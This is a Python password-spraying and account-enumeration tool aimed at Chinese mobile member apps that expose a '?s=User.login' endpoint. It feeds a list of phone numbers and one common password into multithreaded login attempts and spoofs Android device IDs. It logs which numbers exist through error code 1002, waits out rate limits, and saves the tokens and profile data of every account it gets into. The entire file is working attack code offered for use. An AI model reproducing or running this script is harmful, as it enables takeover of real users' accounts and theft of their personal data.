#!/usr/bin/env python3
"""Resume-safe login oracle / credential replay for CN member apps (?s=User.login).

Usage:
  python login_oracle.py --base http://target/ --phones phones.txt --password 123456
  python login_oracle.py --base http://target/ --phones exists.txt --password a123456 --threads 10

Outputs in --outdir:
  hits.jsonl   {phone,pw,uid,token,login_info,userinfo}
  exists.txt   phones that returned 1002 (password wrong)
  done.txt     processed phones (resume skip list)
"""
import argparse
import json
import os
import queue
import threading
import time
import uuid

import requests


def login(base, phone, password, timeout=20):
    u = str(uuid.uuid4())
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; SM-N9760) AppleWebKit/537.36 "
                      "Chrome/120 Mobile Safari/537.36 Channel/ DeviceId/" + u,
        "X-App-UA": "Channel/ DeviceId/" + u,
    }
    url = base + "?s=User.login&plat=1&platform=android&version=2.0.5&device=" + u
    body = {"account": phone, "password": password, "login_type": "password",
            "country_code": "86", "channel": ""}
    r = requests.post(url, headers={**headers, "Content-Type": "application/json"},
                      json=body, timeout=timeout)
    data = r.json().get("data", {})
    return data.get("code"), data.get("info")


def userinfo(base, uid, token, timeout=20):
    u = str(uuid.uuid4())
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10) Chrome/120 Mobile Safari/537.36 "
                      "Channel/ DeviceId/" + u,
        "X-App-UA": "Channel/ DeviceId/" + u,
    }
    url = (base + "?s=User.getUserInfo&plat=1&platform=android&version=2.0.5&device=" + u
           + "&uid=" + str(uid) + "&token=" + str(token))
    try:
        return requests.get(url, headers=headers, timeout=timeout).json()
    except Exception:
        return {}


class Runner:
    def __init__(self, base, outdir, password, threads):
        self.base = base
        self.outdir = outdir
        self.password = password
        self.threads = threads
        self.q = queue.Queue()
        self.lock = threading.Lock()
        self.stats = {"done": 0, "hit": 0, "exists": 0, "err": 0, "limited": 0}
        os.makedirs(outdir, exist_ok=True)
        self.hits = os.path.join(outdir, "hits.jsonl")
        self.exists = os.path.join(outdir, "exists.txt")
        self.done = os.path.join(outdir, "done.txt")

    def worker(self):
        while True:
            try:
                phone = self.q.get_nowait()
            except queue.Empty:
                return
            code, info = None, None
            for _ in range(3):
                try:
                    code, info = login(self.base, phone, self.password)
                    break
                except Exception as exc:
                    code, info = "ERR", str(exc)[:100]
                    time.sleep(2)
            with self.lock:
                self.stats["done"] += 1
                if code == 0 and isinstance(info, dict) and info.get("token"):
                    uid, token = info.get("uid"), info.get("token")
                    rec = {"phone": phone, "pw": self.password, "uid": uid, "token": token,
                           "login_info": info, "userinfo": userinfo(self.base, uid, token)}
                    with open(self.hits, "a") as f:
                        f.write(json.dumps(rec, ensure_ascii=False) + "\n")
                    self.stats["hit"] += 1
                    print("[HIT] %s uid=%s" % (phone, uid), flush=True)
                elif code == 1002:
                    with open(self.exists, "a") as f:
                        f.write(phone + "\n")
                    self.stats["exists"] += 1
                elif code == 1008:
                    self.stats["limited"] += 1
                    time.sleep(4)
                elif code == "ERR":
                    self.stats["err"] += 1
                with open(self.done, "a") as f:
                    f.write(phone + "\n")
                if self.stats["done"] % 100 == 0:
                    print(self.stats, flush=True)
            time.sleep(0.05)

    def run(self, phones):
        done = set(open(self.done).read().split()) if os.path.exists(self.done) else set()
        todo = [p for p in phones if p not in done]
        print("phones=%d todo=%d pw=%s" % (len(phones), len(todo), self.password), flush=True)
        for p in todo:
            self.q.put(p)
        threads = [threading.Thread(target=self.worker, daemon=True) for _ in range(self.threads)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        print("FINAL", self.stats, flush=True)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--phones", required=True)
    ap.add_argument("--password", default="123456")
    ap.add_argument("--threads", type=int, default=10)
    ap.add_argument("--outdir", default="oracle_out")
    args = ap.parse_args()
    phones = []
    seen = set()
    for line in open(args.phones):
        p = line.strip()
        if p and p not in seen:
            seen.add(p)
            phones.append(p)
    Runner(args.base, args.outdir, args.password, args.threads).run(phones)


if __name__ == "__main__":
    main()
